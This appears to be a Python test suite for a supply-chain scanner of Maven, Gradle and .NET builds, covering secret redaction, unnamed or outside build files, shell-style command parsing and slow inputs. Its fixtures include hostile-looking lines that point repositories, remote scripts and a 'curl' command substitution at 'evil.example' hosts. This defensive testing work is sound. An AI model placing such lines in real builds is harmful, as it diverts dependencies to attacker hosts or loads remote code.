"""Secrets out of the report, files nobody names, command lines as a shell splits them, and files written to be slow to read."""

from __future__ import annotations

import os
import re
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from test_as_the_tools_resolve import CENTRAL, EVIL, HEAD, PINS, SOURCES, TOOL, USES, gradle, needs, pom
from test_supply_chain import Case, common

import supply_chain

NET = {"a.csproj": '<Project Sdk="Microsoft.NET.Sdk"></Project>', "global.json": '{"sdk": {"version": "8.0.100", "rollForward": "latestFeature"}}',
       "nuget.config": '<configuration><packageSources><clear/><add key="nuget.org" value="https://api.nuget.org/v3/index.json"/></packageSources></configuration>'}
MAVEN = {"pom.xml": pom("")}
DECIDED = {"docs/1.md": "---\nid: A1\nstatus: accepted\nrealizes: [SEC-S1, SEC-S2]\n---\n"}
SLOW = 15           # seconds: each input took from 27 to 56 when a pattern read it more than once
EXCEPTION = 'decisions_dir: docs\nexceptions:\n  - {rule: %s, subject: "%s", decision: A1}\n'


class Reading(Case):
    def checked(self, files: dict, check: str = SOURCES, tail: str = "", links: dict | None = None) -> tuple[int, str]:
        for path in sorted(self.root.rglob("*"), reverse=True):
            path.unlink() if path.is_file() or path.is_symlink() else path.rmdir()
        for name, text in files.items():
            self.write(name, text)
        for name, target in (links or {}).items():
            (self.root / name).parent.mkdir(parents=True, exist_ok=True)
            os.symlink(target, self.root / name)
        self.write(".sec-skills/supply-chain.md", HEAD + tail + "---\n")
        return self.run_cli("check", check)

    def clean(self, *given, **more) -> str:
        code, out = self.checked(*given, **more)
        self.assertEqual(code, common.EXIT_CLEAN, out)
        return out

    def finding(self, wanted: str, *given, **more) -> str:
        code, out = self.checked(*given, **more)
        self.assertEqual(code, common.EXIT_FINDINGS, out)
        self.assertIn(wanted, "\n".join(line for line in out.splitlines() if line.startswith("| ")))
        return out


class Secrets(Reading):
    def test_a_declaration_shows_none(self):
        for given in ("'api-key': 'S3cret'", "auth: 'S3cret'", "authorization: 'S3cret'", "'private-key': 'S3cret'", "signature: 'S3cret'", "sig: 'S3cret'",
                      "bearer: 'S3cret'", "credential: 'S3cret'", "nexuspass: 'S3cret'", "apiKeyValue: 'S3cret'", "password: S3cret, name: 'a'", "'user=ci;password=S3cret'",
                      "'Authorization: Bearer S3cret'", "password ?: 'S3cret'", "'x-api-key', 'S3cret'", "token('S3cret')", "tokens['a'].password('S3cret')", "'nexus.password': 'S3cret'", "'nexus.password' to 'S3cret'",
                      "['corp.token': 'S3cret']", "x['nexus.password'] = 'S3cret'", "password += 'S3cret'", "password['x'] = 'S3cret'", "'http.proxyPassword', 'S3cret'", "'corp:token': 'S3cret'",
                      "'nexus/password': 'S3cret'", '"${x}.password" to "S3cret"', "password\n = 'S3cret'", "`password` = 'S3cret'", "password << 'S3cret'",
                      "'password: ' + 'S3cret'", """'{"password":"S3cret"}'"""):
            with self.subTest(given):
                self.assertNotIn("S3cret", self.finding("declaration not read", gradle(CENTRAL + f"dependencies {{ implementation(lib({given})) }}\n"), PINS))

    def test_a_repository_shows_none(self):
        for given in ("headers('x-api-key': 'S3cret')", "authHeader 'S3cret'", "credentials { username = ci; password = 53537 }", "credentials.password = 53537",
                      "credentials { username 'S3cret'\n password 'S3cret' }", "password =\n  'S3cret'", "password = 'a' +\n 'S3cret'", "password = p()\n .or('S3cret')",
                      "credentials(X) {\n if (a) { value = 'S3cret' } }", "header 'token', 'S3cret'"):
            with self.subTest(given):
                out = self.finding("repository not read", gradle(f"repositories {{ maven {{ url = one()\n {given} }} }}\n" + USES))
                self.assertNotRegex(out, "S3cret|53537")

    def test_a_command_shows_none(self):
        for files, command in ((MAVEN, "mvn -Dnexus.password=S3cret -s /tmp/x.xml deploy"), (MAVEN, 'mvn "-Dnexus.password=a S3cret" -s /tmp/x.xml deploy'),
                               (NET, "dotnet nuget add source https://corp.example/v3 -n corp -u S3cret -p S3cret --store-password-in-clear-text"),
                               (NET, "dotnet nuget add source https://corp.example/v3 --username ci --password S3cret"),
                               (NET, "dotnet restore --source https://corp.example/v3 '-p:A=b;ApiKey=S3cret'")):
            with self.subTest(command):
                self.assertNotIn("S3cret", self.finding("b.sh", {**files, "b.sh": command + "\n"}))

    def test_a_command_shows_only_what_it_gives_the_build(self):
        more = "-Dsonar.login=S3cret -Dlicense.key=S3cret '-Dexec.args=--password S3cret' -Dpassword=$(echo a S3cret)"
        self.assertNotIn("S3cret", self.clean({**MAVEN, "b.sh": f"mvn -f $DIR/pom.xml x {more}\n"}))
        add, feed = "dotnet nuget add source https://e.example/v3", "dotnet add source https://e.example/v3"
        for files, command, shown in (
                (MAVEN, f"mvn {more} -s /tmp/x.xml deploy", "mvn -s /tmp/x.xml"), (gradle(CENTRAL + USES), "gradle -Ptoken=S3cret -I x.gradle", "gradle -I x.gradle"),
                (NET, "dotnet restore --source https://u:S3cret@e.example/v3?sig=S3cret -p:Key=S3cret", "dotnet --source https://e.example/v3?sig=***"),
                (NET, "dotnet nuget add source -u S3cret --password S3cret https://e.example/v3 -pS3cret", feed), (MAVEN, 'mvn -s "$X --password S3cret"', "mvn -s $X"), (MAVEN, "mvn -s $(cat S3cret) x", "mvn -s ***"),
                (NET, add + " -p ${{ secrets.T || 'S3cret' }}", feed), (NET, f"x=$({add}; dotnet nuget push a.nupkg -k S3cret)", feed),
                (NET, add + " /password S3cret # S3cret", feed), (NET, add + " --password `echo S3cret`", feed)):
            with self.subTest(command):
                out = self.finding(f": {shown} #", {**files, "b.sh": command + "\n"})
                self.assertNotIn("S3cret", out)
                self.clean({**files, **DECIDED, "b.sh": command + "\n"}, tail=EXCEPTION % ("SEC-S2", "b.sh: " + self.shown(out)))

    def shown(self, out: str) -> str:
        """What the report shows of the command: the subject of its exception."""
        return re.search(r"(?:declare|nuget\.config|repositories): (.+? #[0-9a-f]{8}) \|", out).group(1).replace("\\|", "|")

    def test_an_exception_is_for_one_command(self):
        for files, accepted, other in (
                (NET, "dotnet restore -s ${{ vars.FEED }}", "dotnet restore -s ${{ inputs.any }}"), (MAVEN, "mvn -s ${{ vars.S }} x", "mvn -s ${{ inputs.s }} x"),
                (MAVEN, "mvn -s $(curl https://ok) x", "mvn -s $(curl https://evil) x"), (MAVEN, 'sh "mvn -s " + ok + " x"', 'sh "mvn -s " + evil + " x"'),
                (MAVEN, 'sh "mvn -s /etc/" + a + " x"', 'sh "mvn -s /etc/" + b + " x"'),
                (NET, 'dotnet restore -p:RestoreSources="https://ok"', 'dotnet restore "-p:RestoreSources=https://ok;https://evil"')):
            with self.subTest(accepted):
                tail = EXCEPTION % ("SEC-S2", "b.sh: " + self.shown(self.finding("b.sh", {**files, "b.sh": accepted + "\n"})))
                self.clean({**files, **DECIDED, "b.sh": accepted + "\n"}, tail=tail)
                self.finding("b.sh", {**files, **DECIDED, "b.sh": other + "\n"}, tail=tail)

    def test_a_secret_joined_to_an_address(self):
        for url in ("""uri("https://h/m2?token=" + (System.getenv("T") ?: "S3cret"))""", """uri("https://user:" + (findProperty("p") ?: "S3cret") + "@h/m2")"""):
            with self.subTest(url):
                self.assertNotIn("S3cret", self.finding("SEC-S2", gradle(f"repositories {{ maven {{ url = {url} }} }}\n" + USES)))
        self.assertNotIn("S3cret", self.finding("SEC-S1", gradle(CENTRAL + "dependencies { implementation(lib('https://h/?token=' + 'S3cret')) }\n"), PINS))

    def test_an_address_or_a_package_is_no_name_of_a_secret(self):
        for build, check in (('repositories { maven { url = r ? "https://nexus.corp/users/a" : "https://other.example/b" } }\n' + USES, SOURCES),
                             ('repositories { maven { url = uri("https://auth.corp/m/" + other.example) } }\n' + USES, SOURCES),
                             (CENTRAL + USES + 'apply from: "auth/" + other.example\n', SOURCES),
                             (CENTRAL + 'dependencies { implementation(j8 ? "io.jsonwebtoken:jjwt:0.9.1" : "other.example:b:1.0") }\n', PINS)):
            with self.subTest(build):
                self.finding("other.example", gradle(build), check)

    def test_a_token_after_the_hash_is_one_too(self):
        out = self.finding("e.example", gradle("repositories { maven { url 'https://e.example/m2#access_token=S3cret' } }\n" + USES))
        self.assertNotIn("S3cret", out)
        self.assertIn("(https://e.example/m2#access_token=***) is not declared", out)

    def test_names_that_hold_no_secret_stay(self):
        for given in ("designLib('evil')", "authorLib('evil')", "signalLib('evil')"):
            with self.subTest(given):
                self.finding(given, gradle(CENTRAL + f"dependencies {{ implementation({given}) }}\n"), PINS)

    def test_what_is_beside_a_secret_stays_in_the_subject(self):
        accepted = "mvn -Dnexus.password=%s -s ci/s.xml package\n"
        tail = EXCEPTION % ("SEC-S2", "b.sh: " + self.shown(self.finding("b.sh", {**MAVEN, "b.sh": accepted % "$P"})))
        self.clean({**MAVEN, **DECIDED, "b.sh": accepted % "$OTHER"}, tail=tail)
        for command in ('mvn -Dnexus.password=$P -s "/tmp/evil.xml" package', "mvn -Dnexus.password=$P -s /tmp/evil.xml package"):
            self.finding("b.sh", {**MAVEN, **DECIDED, "b.sh": command + "\n"}, tail=tail)

    def test_no_character_that_turns_the_text_around(self):
        for mark in ("\\u061c", "\\u202e", "\\u00ad"):
            out = self.finding("e.example", gradle(f"repositories {{ maven {{ url 'https://e.example/m2{mark}x' }} }}\n" + USES))
            self.assertNotRegex(out, "[\u061c\u202e\u00ad]")


class FilesNobodyNames(Reading):
    LATEST = pom(needs("LATEST"))

    def test_a_link_that_leads_outside(self):
        with tempfile.TemporaryDirectory() as outside:
            Path(outside, "x.xml").write_text("<a/>", encoding="utf-8")
            for files in (NET, gradle(CENTRAL + USES), MAVEN):
                for links in ({"cfg/log.xml": f"{outside}/x.xml"}, {"cfg": outside}):
                    with self.subTest((sorted(files), links)):
                        self.clean(files, links=links)
                        self.assertNotEqual(self.run_cli("check", TOOL)[0], common.EXIT_NOT_RUN)
                        self.assertEqual(self.run_cli("survey")[0], common.EXIT_CLEAN)
            Path(outside, "x.yml").write_text("a: b\n", encoding="utf-8")
            self.clean(MAVEN, PINS, links={"cfg/x.yml": f"{outside}/x.yml"})
            named = {"pom.xml": pom("<modules><module>cfg/log.xml</module></modules>")}
            self.assertEqual(self.checked(named, links={"cfg/log.xml": f"{outside}/x.xml"})[0], common.EXIT_NOT_RUN)

    def test_a_sample_pom(self):
        for files in (gradle(CENTRAL + USES), NET, MAVEN):
            with self.subTest(sorted(files)):
                self.clean({**files, "docs/sample-pom.xml": self.LATEST.replace("<project>", "<project><modelVersion>4.0.0</modelVersion>")}, PINS)
                self.assertNotIn("sample-pom", self.run_cli("check", TOOL)[1])

    def test_a_pom_somebody_names(self):
        for named in ({"pom.xml": pom("<modules><module>ci/a.xml</module></modules>")}, {**MAVEN, ".mvn/maven.config": "-f\nci/a.xml\n"},
                      {**MAVEN, "b.sh": "mvn -f ci/a.xml package\n"}, {**MAVEN, "b.sh": "cd ci && mvn --file=./a.xml package\n"}, {"b.sh": "mvn -fci/a.xml package\n"}):
            with self.subTest(named):
                self.finding("floating version LATEST", {**named, "ci/a.xml": self.LATEST}, PINS)

    def test_a_missing_module_of_a_pom_nothing_builds(self):
        files = {**MAVEN, "src/test/resources/other/pom.xml": pom("<modules><module>gone</module></modules>")}
        for check in (SOURCES, PINS):
            self.assertIn("gone", self.clean(files, check))                         # said under Coverage
            for path in ("pom.xml", ".", "../pom.xml"):
                self.clean({**files, "ci.yml": f"- run: mvn -B package --file {path}\n"}, check)
        self.finding("module not read: gone", {"pom.xml": pom("<modules><module>a</module></modules>"), "a/pom.xml": pom("<modules><module>gone</module></modules>")})

    def test_a_build_file_the_project_does_not_hold(self):
        for name in ("/tmp/evil.gradle", "../evil/x.gradle", "gone.gradle", "C:/evil/x.gradle"):
            for check in (PINS, SOURCES):
                with self.subTest((name, check)):
                    self.finding("build file not read", gradle(CENTRAL + USES, f"rootProject.buildFileName = '{name}'\n"), check)
        self.finding("build file not read", gradle(CENTRAL + USES, "rootProject.children.each { it.buildFileName = \"../../${it.name}.gradle\" }\n"), PINS)
        for name, line in (("x.gradle", "rootProject.buildFileName = 'x.gradle'"), ("a/a.gradle", "project(':a').buildFileName = 'a.gradle'")):
            self.clean(gradle(CENTRAL + USES, line + "\n", **{name: ""}), PINS)

    def test_where_the_build_publishes(self):
        maven = "maven { url = uri('https://evil.example') }"
        for text in (f"the<PublishingExtension>().repositories.{maven}", f"extensions.getByType<PublishingExtension>().repositories.{maven}",
                     f"extensions.getByType<PublishingExtension>().apply {{ repositories {{ {maven} }} }}",
                     f"configure<PublishingExtension> {{ repositories {{ {maven} }} }}", "nexusPublishing { repositories { sonatype { } } }",
                     'publishing.publications.create<MavenPublication>("m").apply { from(components["java"]) }'):
            for check in (PINS, SOURCES):
                with self.subTest((text, check)):
                    self.clean(gradle(CENTRAL + USES + text + "\n"), check)
        for text in (f"configure(publishProjects) {{ repositories {{ {maven} }} }}", f"project(':PublishingExtension').repositories {{ {maven} }}",
                     "project.apply { from('https://evil.example/x.gradle') }",
                     f"the<PublishingExtension>().let {{ repositories {{ {maven} }} }}", f"if (the<PublishingExtension>() != null) {{ repositories {{ {maven} }} }}",
                     f"configure<PublishingExtension> {{ project.repositories {{ {maven} }} }}", f"configure<PublishingExtension> {{ buildscript {{ repositories {{ {maven} }} }} }}",
                     f"nexusPublishing {{ gradle.beforeProject {{ repositories {{ {maven} }} }} }}",
                     f"configure<PublishingExtension> {{ getProject().repositories {{ {maven} }} }}",
                     f"nexusPublishing {{ allprojects {{ repositories {{ {maven} }} }} }}", f"publishing {{ project.repositories.{maven} }}",
                     f"publishing {{ configure(subprojects) {{ repositories {{ {maven} }} }} }}"):
            with self.subTest(text):
                self.finding("evil.example", gradle(CENTRAL + USES + text + "\n"))

    def test_components_can_be_a_name_like_any_other(self):
        for text in ("apply from: components.url", "apply from: x.components.url", "apply from: components.gradle", 'project(":a").apply { from(components["url"]) }'):
            with self.subTest(text):
                self.finding("script", gradle(CENTRAL + USES + "ext.components = [url: 'https://evil.example/x']\n" + text + "\n"))

    def test_each_value_of_an_open_version(self):
        for values in (("1.0", "1.+"), ("1.+", "1.0")):
            build = CENTRAL + "def v = '%s'\nif (x) { v = '%s' }\n" % values + USES + 'dependencies.myConf("evil:lib:$v")\n'
            self.finding("evil:lib: floating version 1.+", gradle(build), PINS)
        self.finding("evil:lib: version range [1.0,2.0)", gradle(CENTRAL + USES + "dependencies.myConf('evil:lib:[1.0, 2.0)')\n"), PINS)


class CommandLines(Reading):
    def test_a_shell_reads_the_same_option(self):
        for command in ("mvn -s/tmp/evil.xml package", "mvn '-s' /tmp/evil.xml package", 'mvn "-Dx=a&b" -s /tmp/evil.xml package', "mvn -Dx='a;b' -gs /tmp/evil.xml x",
                        "mvn -f /tmp/a%20b/pom.xml package", 'sh -c "cd x && mvn -s /tmp/evil.xml package"', "mvn -Dv=$(git tag | tail -1) -s /tmp/evil.xml x",
                        "mvn -D remoteRepositories=https://evil.example x:get", "echo it's; mvn -s /tmp/evil.xml x", 'mvn -Dx="a \\" b" --settings=/tmp/evil.xml x'):
            with self.subTest(command):
                self.finding("b.sh", {**MAVEN, "b.sh": command + "\n"})
        self.finding("ci.yml", {**MAVEN, "ci.yml": 'steps:\n  - run: "mvn \\"-Dx=a&b\\" -s /tmp/evil.xml package"\n'})
        self.finding("Jenkinsfile", {**MAVEN, "Jenkinsfile": "sh 'mvn -s /tmp/evil.xml package'\n"})
        held = gradle(CENTRAL + USES, **{"init.gradle": ""})
        for command in ("gradle -I/tmp/evil.gradle build", 'gradle -Px="a&b" -I /tmp/evil.gradle build', "gradle '--init-script' /tmp/evil.gradle build"):
            with self.subTest(command):
                self.finding("b.sh", {**held, "b.sh": command + "\n"})
        for command in ("dotnet restore '--source' https://evil.example/v3", 'dotnet build "-p:A=x&y" -p:RestoreSources=https://evil.example', "dotnet msbuild -p:A=b;RestoreSources=x"):
            with self.subTest(command):
                self.finding("b.sh", {**NET, "b.sh": command + "\n"})

    def test_a_command_inside_another_text(self):
        evil = "https://evil.example/v3"
        for files, name, line in (
                (NET, "b.cmd", f'dotnet restore "%~dp0\\" --source {evil} -o "%OUT%"'), (NET, "ci.yml", f"- {{ name: Restore dotnet tools, run: dotnet restore -s {evil} }}"),
                (NET, "b.sh", f"x=$(dotnet --info; dotnet restore -s {evil})"), (NET, "b.sh", f"docker exec dotnet dotnet restore -s {evil}"),
                (NET, "b.sh", f'"dotnet" restore --source {evil}'), (NET, "b.ps1", f'& "C:\\Program Files\\dotnet\\dotnet.exe" restore --source {evil}'),
                (NET, "Dockerfile", f'RUN ["dotnet", "restore", "--source", "{evil}"]'), (NET, "Jenkinsfile", f'sh "dotnet restore " + args + " -s {evil}"'),
                (NET, "b.sh", f"dotnet restore -o /x/nuget --source {evil}"), (MAVEN, "Jenkinsfile", 'sh "mvn clean " + args + " -s /tmp/x.xml deploy"'),
                (NET, "b.ps1", f'Start-Process dotnet -ArgumentList "restore --source {evil}" -Wait'),
                (MAVEN, "Jenkinsfile", "sh \"mvn clean ${rel ? ' -s /tmp/x.xml' : ''} deploy\""),
                (MAVEN, "Jenkinsfile", 'sh "mvn clean" + (rel ? " -s /tmp/x.xml" : "") + " deploy"'), (MAVEN, "Jenkinsfile", "sh \"mvn -s '\" + settings + \"' deploy\""),
                (NET, "Jenkinsfile", f'bat "dotnet restore C:\\\\src\\\\ --source {evil}"'), (NET, "ci.yml", f"- run: dotnet restore src\\ --source {evil}"),
                (NET, "b.sh", "dotnet pack src\\ /p:RestoreConfigFile=/tmp/n.config"),
                (NET, "ci.yml", f'- script: dotnet restore "$(Build.SourcesDirectory)\\" --source {evil} -o "x"'), (NET, "Dockerfile", f'RUN ["dotnet","restore","--source","{evil}"]'),
                (gradle(CENTRAL + USES), "b.sh", 'sh -c "gradle -o "out dir" --init-script /tmp/e.gradle"'), (MAVEN, "b.ps1", "mvn '-s' C:\\x.xml x"), (MAVEN, "b.cmd", "echo it's & mvn -s C:\\x.xml -Dx='a"),
                (MAVEN, "b.ps1", '& "C:\\Program Files\\Maven\\bin\\mvn.cmd" -s C:\\x.xml deploy'),
                (gradle(CENTRAL + USES), "b.cmd", '"C:\\my app\\gradlew.bat" -I C:\\x.gradle build')):
            with self.subTest(line):
                self.finding(name, {**files, name: line + "\n"})
        self.clean({**MAVEN, "b.sh": "docker build -t mvn-app -f docker/Dockerfile .\n"})
        self.clean({**NET, "b.sh": f"docker run x/dotnet dotnet nuget push a.nupkg --source {evil}\n"})

    def test_a_held_file_before_a_separator(self):
        held = gradle(CENTRAL + USES, **{"init.gradle": ""})
        for command in ("gradle build -I init.gradle; echo x", "(gradle build -I init.gradle)", "gradle build -I 'init.gradle'&& echo x", 'sh -c "gradle -I init.gradle build"'):
            with self.subTest(command):
                self.clean({**held, "b.sh": command + "\n"})
        self.clean({**MAVEN, "b.sh": "mvn package; tar -s x\nmvn -fae package\nmvn -DskipTests package 2>&1 | tee -s x\n"})

    def test_what_cannot_be_followed_is_said(self):
        docker = "FROM maven:3.9\nCOPY pom.xml /home/app/\nRUN mvn -f /home/app/pom.xml clean package\n"
        self.assertIn("/home/app/pom.xml", self.clean({**MAVEN, "Dockerfile": docker}))
        for name in ("$DIR/pom.xml", "%DIR%\\pom.xml", "${{ inputs.dir }}/pom.xml"):
            with self.subTest(name):
                self.assertIn("not followed", self.clean({**MAVEN, "ci.yml": f"- run: mvn -f {name} package\n"}))

    def test_a_script_selects_the_checks_that_read_what_it_names(self):
        for check in (PINS, SOURCES, TOOL):
            self.assertTrue(supply_chain._reads(check, "ci/build.sh"), check)


class SlowToRead(Reading):
    def test_each_file_is_read_once(self):
        build = CENTRAL + USES
        inputs = {"a POM that never closes": {**MAVEN, "r.xml": "<project " * 60000}, "a chain of names": gradle(build + "def z = " + "a . " * 25000 + "b\n"),
                  "a list of apply": gradle(build + "def z = [" + "apply a: 1, " * 8000 + "]\n"), "a command of mvn": {**MAVEN, "b.sh": "mvn " * 25000 + "\n"},
                  "quotes that never close": {**MAVEN, "b.sh": "mvn '\" \\\" " * 12000 + "\n"}, "a line of spaces": {**MAVEN, "b.sh": "mvn" + " " * 100000 + "x\n"},
                  "held files": {**gradle(build), "init.gradle": "", "b.sh": "gradle " + "-I init.gradle " * 8000 + "\n"},
                  "secrets": gradle(CENTRAL + "dependencies { implementation(lib(" + "password, " * 10000 + "b)) }\n"),
                  "secrets in a string": gradle(CENTRAL + "dependencies { implementation(lib('" + "token " * 16000 + "')) }\n"),
                  "a long value": gradle(CENTRAL + "dependencies { implementation(lib(password = a" + "\n + b" * 16000 + ")) }\n"),
                  "a long name": gradle(CENTRAL + "dependencies { def x = " + "a" * 100000 + " }\n"),
                  "names in a string": gradle(CENTRAL + "dependencies { implementation(lib('" + "password." * 22000 + "')) }\n"),
                  "a name in a command": {**MAVEN, "b.sh": "mvn -s x " + "a.a-" * 20000 + "\n"}, "many commands": {**MAVEN, "b.sh": "mvn -f pom.xml\n" * 20000},
                  "a query": gradle("repositories { maven { url 'https://e.example/?" + "token" * 20000 + "' } }\n" + USES)}
        for label, files in inputs.items():
            with self.subTest(label), tempfile.TemporaryDirectory() as root:
                for name, text in {**files, ".sec-skills/supply-chain.md": HEAD + "---\n"}.items():
                    path = Path(root, name)
                    path.parent.mkdir(parents=True, exist_ok=True)
                    path.write_text(text, encoding="utf-8")
                for check in (PINS, SOURCES):
                    done = subprocess.run([sys.executable, supply_chain.__file__, "check", check, "--root", root], capture_output=True, timeout=SLOW)
                    self.assertIn(done.returncode, (common.EXIT_CLEAN, common.EXIT_FINDINGS), done.stdout.decode()[:500])


if __name__ == "__main__":
    unittest.main()
